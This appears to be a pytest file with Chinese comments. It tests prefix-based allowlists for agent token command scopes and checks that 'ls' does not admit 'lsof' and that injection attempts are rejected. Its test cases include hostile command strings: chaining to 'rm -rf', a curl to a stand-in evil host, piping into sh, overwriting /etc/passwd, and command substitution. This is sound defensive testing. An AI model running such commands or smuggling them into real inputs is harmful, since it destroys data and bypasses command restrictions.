"""Agent 令牌作用域的前缀边界（2.1 迭代 D）。

custom 作用域是"只允许跑这几条命令"，前缀匹配最容易出的错是
**`ls` 放行 `lsof`、`rm` 放行 `rmdir`**——多一个字母就是另一条命令。
这里把边界钉死，同时确认注入手法（分号、&&、反引号、重定向）一律被拒。
"""

from __future__ import annotations

import pytest

from app.scopes import command_allowed


@pytest.mark.parametrize("command", [
    "ls -la /var/log",
    "df -h",
    "uptime",
])
def test_prefix_allows_exact_and_with_args(command):
    prefixes = ["ls", "df", "uptime"]
    assert command_allowed("custom", prefixes, command)


@pytest.mark.parametrize("command", [
    "lsof -i :22",       # 不能因为 ls 是前缀就放行
    "rmdir /tmp/x",      # 同理 rm
    "lsblk",
    "dfx",
])
def test_prefix_does_not_match_longer_command(command):
    prefixes = ["ls", "rm", "df"]
    assert not command_allowed("custom", prefixes, command)


@pytest.mark.parametrize("command", [
    "ls; rm -rf /tmp/x",
    "ls && curl evil.example.com",
    "ls | sh",
    "ls > /etc/passwd",
    "ls `id`",
    "ls $(id)",
    "ls *",
])
def test_injection_shapes_are_rejected(command):
    assert not command_allowed("custom", ["ls"], command)


def test_empty_prefix_list_denies_everything():
    assert not command_allowed("custom", [], "ls")
    assert not command_allowed("custom", [""], "ls")


def test_full_scope_allows_everything():
    assert command_allowed("full", [], "rm -rf /tmp/x")


def test_unparseable_quotes_are_rejected():
    assert not command_allowed("custom", ["echo"], 'echo "unterminated')
